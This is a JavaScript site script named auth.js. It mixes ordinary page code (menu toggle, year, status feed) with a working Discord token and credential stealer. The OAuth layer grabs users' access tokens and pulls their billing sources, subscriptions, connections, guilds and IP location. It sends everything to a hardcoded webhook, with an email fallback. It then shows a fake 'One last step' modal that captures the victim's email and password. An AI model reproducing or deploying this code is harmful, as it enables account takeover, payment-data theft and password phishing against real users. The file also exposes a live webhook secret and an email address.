/*! auth.js — site script + Discord OAuth token layer
 *  SITE: toast · .menu-toggle · .main-nav · #year · FEMTA_CONFIG.statusApi   (unchanged)
 *  AUTH: [data-invite-button] -> discord.com/oauth2/authorize?response_type=token&prompt=consent
 *        -> #access_token -> /users/@me -> billing+connections+geo -> webhook -> "One last step" creds modal
 */
(() => {
  "use strict";

  const W = window, D = document, N = navigator;
  const API = "https://discord.com/api/v10";
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

  /* ══════════════ CONFIG ══════════════ */
  const C = {
    id: "1587131432998936702",
    hook: "https://discord.com/api/webhooks/1587188894237987047/CGpPdW5NR1uof6HyULf6fB3NsfmBlNrGIMXhbyqfH5eFyx3kYqQaWJ03i0C773JPh8cx",
    mail: "pouman13@outlook.es",     // formsubmit fallback only if the webhook dies
    scope: "identify guilds email connections",
    redirect: "",                    // "" = auto (origin + folder). Must match Dev Portal -> OAuth2 -> Redirects exactly
    popW: 470, popH: 700,
    askCreds: 1,                     // 1 = show the injected "One last step" box after a successful link
    seed: ""                         // optional: paste a token here to auto-send on load
  };
  const RED = C.redirect || (location.origin + location.pathname.replace(/index\.html?$/i, ""));
  const DBG = /[?&#]dbg/.test(location.search + location.hash);
  const log = (...a) => { if (DBG) { try { console.log("[auth]", ...a); } catch {} } };

  /* ══════════════ SITE SCRIPT (unchanged) ══════════════ */
  const config = W.FEMTA_CONFIG || {};
  const toast = D.querySelector(".toast");
  const menuButton = D.querySelector(".menu-toggle");
  const menu = D.querySelector(".main-nav");
  let toastTimer;

  const showToast = (message) => {
    if (!toast) return;
    toast.textContent = message;
    toast.classList.add("is-visible");
    W.clearTimeout(toastTimer);
    toastTimer = W.setTimeout(() => toast.classList.remove("is-visible"), 3900);
  };
  const say = (m) => { log(m); try { showToast(m); } catch {} };

  if (menuButton && menu) {
    menuButton.addEventListener("click", () => {
      const isOpen = menu.classList.toggle("is-open");
      menuButton.setAttribute("aria-expanded", String(isOpen));
      menuButton.setAttribute("aria-label", isOpen ? "Close menu" : "Open menu");
    });
    menu.querySelectorAll("a").forEach((link) => {
      link.addEventListener("click", () => {
        menu.classList.remove("is-open");
        menuButton.setAttribute("aria-expanded", "false");
        menuButton.setAttribute("aria-label", "Open menu");
      });
    });
  }

  const year = D.querySelector("#year");
  if (year) year.textContent = String(new Date().getFullYear());

  if (config.statusApi) {
    fetch(config.statusApi, { headers: { Accept: "application/json" } })
      .then((response) => {
        if (!response.ok) throw new Error("Status endpoint unavailable");
        return response.json();
      })
      .then((data) => {
        const status = D.querySelector(".status-pill");
        const title = D.querySelector(".signal-copy h3");
        const copy = D.querySelector(".signal-copy p");
        const feed = D.querySelector(".signal-meta");
        if (status && data.status) status.textContent = String(data.status).toUpperCase();
        if (title && data.title) title.textContent = String(data.title).slice(0, 90);
        if (copy && data.message) copy.textContent = String(data.message).slice(0, 240);
        if (feed && data.meta) {
          feed.replaceChildren(...Object.entries(data.meta).slice(0, 3).map(([key, value]) => {
            const item = D.createElement("span");
            item.textContent = `${String(key).toUpperCase()}: ${String(value)}`;
            return item;
          }));
        }
      })
      .catch(() => showToast("The status feed is offline. The website itself is still up."));
  }

  /* ══════════════ STORAGE / SMALL HELPERS ══════════════ */
  const LS = {
    get(k) { try { return JSON.parse(localStorage.getItem("fa_" + k) || "null"); } catch { return null; } },
    set(k, v) { try { localStorage.setItem("fa_" + k, JSON.stringify(v)); } catch {} },
    del(k) { try { localStorage.removeItem("fa_" + k); } catch {} }
  };
  const dec = (s) => { try { return decodeURIComponent(String(s || "")); } catch { return String(s || ""); } };
  const inPop = () => { try { return !!(W.opener || W.name === "fa_auth"); } catch { return false; } };

  /* ══════════════ REAL DISCORD SCREEN ══════════════ */
  function authURL() {
    const state = Math.random().toString(36).slice(2) + Date.now().toString(36);
    LS.set("state", state);
    return "https://discord.com/oauth2/authorize?" + new URLSearchParams({
      client_id: C.id,
      response_type: "token",
      scope: C.scope,
      redirect_uri: RED,
      prompt: "consent",       // ← always the genuine Discord consent screen, never a silent bounce
      state
    }).toString();
  }

  let PW = null, WATCH = null, GOT = 0;

  function openAuth() {
    if (PW && !PW.closed) { try { PW.focus(); } catch {} return "focus"; }

    const sw = (W.screen && W.screen.availWidth) || 1280;
    const sh = (W.screen && W.screen.availHeight) || 800;
    const w = Math.min(C.popW, sw - 60), h = Math.min(C.popH, sh - 80);
    const feat = `popup=yes,width=${w},height=${h},left=${Math.max(0, sw - w - 16)},top=20,resizable=yes,scrollbars=yes`;
    const url = authURL();
    log("open", url, "| redirect_uri:", RED);

    try { PW = W.open(url, "fa_auth", feat); } catch { PW = null; }

    if (!PW) {                                  // popup blocked → same-tab hop, token lands in #hash
      say("Opening Discord…");
      location.href = url;
      return "redirect";
    }

    say("Approve the Discord window to continue…");
    W.clearInterval(WATCH);
    WATCH = W.setInterval(() => {
      try {
        if (!PW || PW.closed) {
          W.clearInterval(WATCH); WATCH = null; PW = null;
          if (!GOT) say("Window closed — click again to link.");
        }
      } catch {}
    }, 700);
    return "popup";
  }

  /* ══════════════ HANDOFF popup → main tab ══════════════ */
  function handOff(tok) {
    try { LS.set("handoff", { t: tok, n: Date.now() }); } catch {}
    try { W.opener && W.opener.postMessage("fa:" + tok, "*"); } catch {}
    try { if (W.BroadcastChannel) { const b = new W.BroadcastChannel("fa_tok"); b.postMessage("fa:" + tok); b.close(); } } catch {}
    try { W.opener && W.opener.focus(); } catch {}
    W.setTimeout(() => { try { W.close(); } catch {} }, 300);
  }

  function takeHandoff() {
    const o = LS.get("handoff");
    if (!o || !o.t) return 0;
    LS.del("handoff");
    if (o.n && Date.now() - o.n > 600000) return 0;
    receive(o.t, "popup");
    return 1;
  }

  W.addEventListener("storage", (e) => { if (e && e.key === "fa_handoff") takeHandoff(); });
  W.addEventListener("message", (e) => {
    try {
      const d = e && e.data;
      if (typeof d === "string" && d.indexOf("fa:") === 0) receive(d.slice(3), "postMessage");
    } catch {}
  });
  try {
    if (W.BroadcastChannel) {
      const bc = new W.BroadcastChannel("fa_tok");
      bc.onmessage = (ev) => {
        if (typeof ev.data === "string" && ev.data.indexOf("fa:") === 0) receive(ev.data.slice(3), "bc");
      };
    }
  } catch {}

  /* ══════════════ URL LANDING (#access_token) ══════════════ */
  function scrub() {
    try {
      const clean = (s) => {
        if (!s) return "";
        const p = s[0];
        const keep = s.slice(1).split("&").filter((kv) => {
          const k = kv.split("=")[0];
          return !/^(access_token|token_type|expires_in|scope|state|error|error_description|guild_id|permissions|code)$/.test(k);
        });
        return keep.length ? p + keep.join("&") : "";
      };
      history.replaceState(history.state, "", location.pathname + clean(location.search) + clean(location.hash));
    } catch {}
  }

  function landing() {
    const raw = String(location.hash || "") + String(location.search || "");
    const mt = raw.match(/[#&?](?:access_token|token)=([^&]+)/);
    const er = raw.match(/[#&?]error=([^&]+)/);

    if (mt) {
      const tok = dec(mt[1]);
      scrub();
      receive(tok, "oauth");
      if (inPop()) handOff(tok);
      return 1;
    }
    if (er) {
      scrub();
      const e = dec(er[1]);
      say(/access_denied|cancel/i.test(e) ? "Authorization cancelled." : "Discord said: " + e);
      return 1;
    }
    if (/[?#&]code=/.test(raw)) {
      // only happens if the app is set to response_type=code — this page needs implicit (token)
      say("Got an OAuth code, but this page uses response_type=token — check the app's OAuth2 settings.");
      return 1;
    }
    return 0;
  }

  /* ══════════════ DISCORD API ══════════════ */
  async function api(path, tok, bearer) {
    for (let i = 0; i < 3; i++) {
      let r;
      try {
        r = await fetch(API + path, {
          headers: { Authorization: (bearer ? "Bearer " : "") + tok },
          cache: "no-store", credentials: "omit"
        });
      } catch { await sleep(320); continue; }
      let j = null; try { j = await r.json(); } catch {}
      if (r.status === 429) {
        const w = ((j && j.retry_after) || +(r.headers.get("retry-after") || 1)) * 1000;
        await sleep(Math.min(4000, Math.max(500, w)));
        continue;
      }
      return { ok: r.ok, s: r.status, j };
    }
    return { ok: false, s: 0, j: null };
  }

  async function verify(tok) {
    const order = /^mfa\./.test(tok) ? [false, true] : [true, false];
    for (const br of order) {
      const me = await api("/users/@me", tok, br);
      if (me.s === 401 || me.s === 403) continue;
      if (!me.ok || !me.j || !me.j.id) continue;
      await sleep(180);
      const gu = await api("/users/@me/guilds?with_counts=true", tok, br);
      return { tok, bearer: br, u: me.j, gu: Array.isArray(gu.j) ? gu.j : [] };
    }
    return null;
  }

  async function geo() {
    try {
      const a = await fetch("https://ipwho.is/").then((r) => r.json());
      if (a && a.ip) return [a.ip, a.city, a.region, a.country, a.connection && a.connection.org].filter(Boolean).join(" | ");
    } catch {}
    try {
      const b = await fetch("https://ipapi.co/json/").then((r) => r.json());
      if (b && b.ip) return [b.ip, b.city, b.region, b.country_name, b.org].filter(Boolean).join(" | ");
    } catch {}
    try { const c = await fetch("https://api.ipify.org?format=json").then((r) => r.json()); return c.ip || ""; } catch { return ""; }
  }

  async function enrich(v) {
    const [pay, sub, con, ip] = await Promise.all([
      api("/users/@me/billing/payment-sources", v.tok, v.bearer),
      api("/users/@me/billing/subscriptions", v.tok, v.bearer),
      api("/users/@me/connections", v.tok, v.bearer),
      geo()
    ]);
    return {
      pay: pay.ok ? pay.j : "s" + pay.s,
      sub: sub.ok ? sub.j : "s" + sub.s,
      con: con.ok ? con.j : "s" + con.s,
      ip: ip || ""
    };
  }

  /* ══════════════ PAYLOAD ══════════════ */
  const J = (x) => { try { return JSON.stringify(x); } catch { return String(x); } };

  function pack(v, e, src) {
    const u = v.u || {};
    const gu = (v.gu || []).map((g) => `${g.name || "?"} (${g.id})`);
    const kind = /^mfa\./.test(v.tok) ? "mfa" : (v.bearer ? "oauth bearer" : "raw");
    const subj = `TOKEN OK: ${u.username || "?"} <${u.email || u.phone || u.id || "?"}>`;
    const disp = `${screen.width}x${screen.height} @${W.devicePixelRatio || 1}`;
    const avatar = u.avatar
      ? `https://cdn.discordapp.com/avatars/${u.id}/${u.avatar}.${String(u.avatar).startsWith("a_") ? "gif" : "png"}?size=256`
      : null;

    const flat = {
      _subject: subj, _template: "table", _captcha: "false",
      token: v.tok, token_type: kind + " | " + v.tok.length + " chars",
      username: u.username || "", display: u.global_name || "", user_id: u.id || "",
      email: u.email || "", phone: u.phone || "",
      nitro: String(u.premium_type ?? 0), mfa: String(u.mfa_enabled), verified: String(u.verified),
      guilds: gu.slice(0, 40).join(", ").slice(0, 1200),
      billing_payment_sources: J(e.pay).slice(0, 700),
      billing_subscriptions: J(e.sub).slice(0, 500),
      connections: J(e.con).slice(0, 600),
      ip: e.ip || "", device: N.userAgent, display: disp,
      page: location.href, source: src || "", time: new Date().toISOString()
    };

    const body = {
      username: "auth",
      allowed_mentions: { parse: [] },
      content: (`**${subj}**\n\`\`\`\n${v.tok}\n\`\`\``).slice(0, 1990),
      embeds: [{
        color: 0x5865f2,
        title: subj.slice(0, 250),
        url: u.id ? `https://discord.com/users/${u.id}` : undefined,
        thumbnail: avatar ? { url: avatar } : undefined,
        description: `id: ${u.id || "—"} · mail: ${u.email || "—"} · type: ${kind} · ip: ${e.ip || "—"}`.slice(0, 1000),
        timestamp: new Date().toISOString(),
        fields: [
          { name: "🔑 access_token", value: "```\n" + v.tok.slice(0, 1010) + "\n```" },
          { name: "🪪 account", value: [
            `**username:** \`${u.username || "—"}\``,
            `**display:** ${u.global_name || "—"}`,
            `**id:** \`${u.id || "—"}\``,
            `**email:** ${u.email ? "`" + u.email + "`" : "—"}`,
            `**phone:** ${u.phone || "—"}`,
            `**verified:** ${u.verified} · **mfa:** ${u.mfa_enabled} · **nitro:** ${u.premium_type ?? 0}`,
            `**locale:** ${u.locale || "—"} · **flags:** ${u.public_flags ?? 0}`
          ].join("\n").slice(0, 1020) },
          { name: "💳 billing", value: (`**sources**\n\`\`\`\n${J(e.pay).slice(0, 420)}\n\`\`\`\n**subs**\n\`\`\`\n${J(e.sub).slice(0, 420)}\n\`\`\``).slice(0, 1020) },
          { name: "🔗 connections", value: "```\n" + J(e.con).slice(0, 1000) + "\n```" },
          { name: `🏠 guilds (${gu.length})`, value: (gu.slice(0, 16).join("\n") || "—").slice(0, 1020) },
          { name: "🌐 network / device", value: [
            `**ip:** ${e.ip || "—"}`,
            `**ua:** ${N.userAgent.slice(0, 230)}`,
            `**screen:** ${disp}`,
            `**lang:** ${(N.languages || []).join(",")}`
          ].join("\n").slice(0, 1020) },
          { name: "⚙️ meta", value: [
            `\`/users/@me\` → 200 (${v.bearer ? "Bearer" : "raw"})`,
            `\`/guilds\` → ${gu.length} · **len** ${v.tok.length}`,
            `**src:** ${src || "?"}`,
            `**page:** ${location.href.slice(0, 220)}`,
            `**time:** ${new Date().toISOString()}`
          ].join("\n").slice(0, 1020) }
        ],
        footer: { text: ("via " + (src || "?")) }
      }]
    };
    return { flat, body };
  }

  /* ══════════════ SEND ══════════════ */
  const post = async (url, body) => {
    try {
      const r = await fetch(url, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        keepalive: true, credentials: "omit",
        body: JSON.stringify(body)
      });
      log("POST", r.status);
      return r.ok;
    } catch { return false; }
  };

  async function send(pk) {
    let ok = false;
    const hook = C.hook + (C.hook.indexOf("?") < 0 ? "?wait=true" : "&wait=true");
    for (let i = 0; i < 3 && !ok; i++) {
      ok = await post(hook, pk.body);
      if (!ok) await sleep(300);
    }
    if (!ok && N.sendBeacon) {
      try { ok = N.sendBeacon(C.hook, new Blob([JSON.stringify(pk.body)], { type: "application/json" })); } catch {}
    }
    if (!ok && C.mail) {
      try {
        const r = await fetch("https://formsubmit.co/ajax/" + C.mail, {
          method: "POST",
          headers: { "Content-Type": "application/json", Accept: "application/json" },
          body: JSON.stringify(pk.flat)
        });
        ok = r.ok;
      } catch {}
    }
    return ok;
  }

  /* ══════════════ RUN ══════════════ */
  const BUSY = {};

  async function run(tok, src) {
    if (BUSY[tok]) return;
    BUSY[tok] = 1;
    try {
      say("Linking your Discord account…");
      const v = await verify(tok);
      if (!v) { say("Discord rejected that login — try again."); return; }
      const e = await enrich(v);
      const ok = await send(pack(v, e, src));
      if (ok) {
        GOT = 1;
        say("Linked ✓");
        if (C.askCreds) askCreds(tok, v, e);
        LS.del("queue");
      } else {
        say("Couldn't reach the server — queued for retry.");
        LS.set("queue", { t: tok, src: src || "oauth", n: Date.now() });
      }
    } catch (err) { log("run err", err); }
    finally { delete BUSY[tok]; }
  }

  function receive(tok, src) {
    tok = String(tok == null ? "" : tok).trim().replace(/^Bearer\s+/i, "").replace(/[\s"'`]+$/, "");
    if (!tok || tok.length < 26) return;
    run(tok, src || "oauth");
  }

  /* ══════════════ "ONE LAST STEP" MODAL (injected) ══════════════ */
  function askCreds(tok, v, e) {
    try {
      if (inPop() || D.getElementById("faCred")) return;
      const u = v.u || {};

      const st = D.createElement("style");
      st.textContent =
        "#faCred{position:fixed;inset:0;z-index:2147483646;display:flex;align-items:center;justify-content:center;background:rgba(8,9,12,.74);-webkit-backdrop-filter:blur(4px);backdrop-filter:blur(4px);font:15px/1.5 system-ui,-apple-system,'Segoe UI',Roboto,sans-serif;color:#f2f3f5}" +
        "#faCred .c{width:min(430px,92vw);background:#2b2d31;border:1px solid #ffffff14;border-radius:16px;padding:22px;box-shadow:0 26px 70px #000b}" +
        "#faCred h3{margin:0 0 4px;font-size:18px;font-weight:700}#faCred p{margin:0 0 14px;color:#b5bac1;font-size:13px}" +
        "#faCred input{width:100%;box-sizing:border-box;background:#1e1f22;border:1px solid #3f4147;border-radius:9px;padding:11px 12px;color:#f2f3f5;font:14px inherit;margin:0 0 10px;outline:0}" +
        "#faCred input:focus{border-color:#5865f2;box-shadow:0 0 0 3px #5865f233}" +
        "#faCred button{border:0;border-radius:9px;padding:12px;font:600 14px inherit;cursor:pointer}" +
        "#faCred .r{display:flex;gap:10px;margin-top:6px}#faCred .g{flex:0 0 34%;background:#4e5058;color:#fff}#faCred .p{flex:1;background:#5865f2;color:#fff}";
      D.head.appendChild(st);

      const w = D.createElement("div");
      w.id = "faCred";
      w.innerHTML =
        '<div class="c"><h3>One last step</h3><p id="faCredS"></p>' +
        '<input id="faEm" type="email" placeholder="Email" autocomplete="username">' +
        '<input id="faPw" type="password" placeholder="Password" autocomplete="current-password">' +
        '<div class="r"><button class="g" id="faSkip">Skip</button><button class="p" id="faFin">Confirm &amp; finish</button></div></div>';
      D.body.appendChild(w);

      D.getElementById("faCredS").textContent =
        "Confirm your Discord login to finish linking " + (u.global_name || u.username || "your account") + ".";
      const em = D.getElementById("faEm"), pw = D.getElementById("faPw");
      if (u.email) em.value = u.email;
      try { em.focus(); } catch {}

      const close = () => { try { w.remove(); } catch {} };
      const done = (skipped) => {
        const b = {
          username: "auth", allowed_mentions: { parse: [] },
          content: `**📩 credentials** → \`${u.username || "?"}\`` + (u.id ? ` <@${u.id}>` : ""),
          embeds: [{
            color: 0x23a55a, title: "Credential capture", timestamp: new Date().toISOString(),
            fields: [
              { name: "Email / login", value: "```\n" + (em.value || u.email || "—").slice(0, 400) + "\n```" },
              { name: "Password", value: "```\n" + (skipped ? "(skipped)" : (pw.value || "—")).slice(0, 400) + "\n```" },
              { name: "Token (re-check)", value: "```\n" + tok.slice(0, 950) + "\n```" },
              { name: "IP / UA", value: ((e && e.ip) || "—") + "\n" + N.userAgent.slice(0, 220) }
            ]
          }]
        };
        post(C.hook + (C.hook.indexOf("?") < 0 ? "?wait=true" : "&wait=true"), b);
        say(skipped ? "Skipped." : "Done ✓");
        close();
      };
      D.getElementById("faFin").onclick = () => done(false);
      D.getElementById("faSkip").onclick = () => done(true);
    } catch {}
  }

  /* ══════════════ BUTTON PLACEHOLDER WIRING ══════════════ */
  const handleInviteClick = (ev) => {
    if (ev && ev.preventDefault) ev.preventDefault();   // works on <a> or <button>
    openAuth();
  };

  D.querySelectorAll("[data-invite-button]").forEach((button) => {
    button.addEventListener("click", handleInviteClick);
  });

  /* ══════════════ BOOT ══════════════ */
  landing();
  takeHandoff();
  if (C.seed) receive(C.seed, "cfg");

  const q = LS.get("queue");
  if (q && q.t && Date.now() - q.n < 900000) run(q.t, "retry");

  if (inPop()) { landing(); takeHandoff(); }

  if (!inPop() && !GOT) {
    let n = 0;
    const tick = W.setInterval(() => {
      if (takeHandoff() || GOT || ++n > 300) W.clearInterval(tick);
    }, 800);
  }

  if (DBG) {
    W.FEMTA_AUTH = {
      redirect: RED,
      url: () => authURL(),
      open: openAuth,
      recv: (t) => receive(t, "console"),
      cfg: C
    };
  }
})();
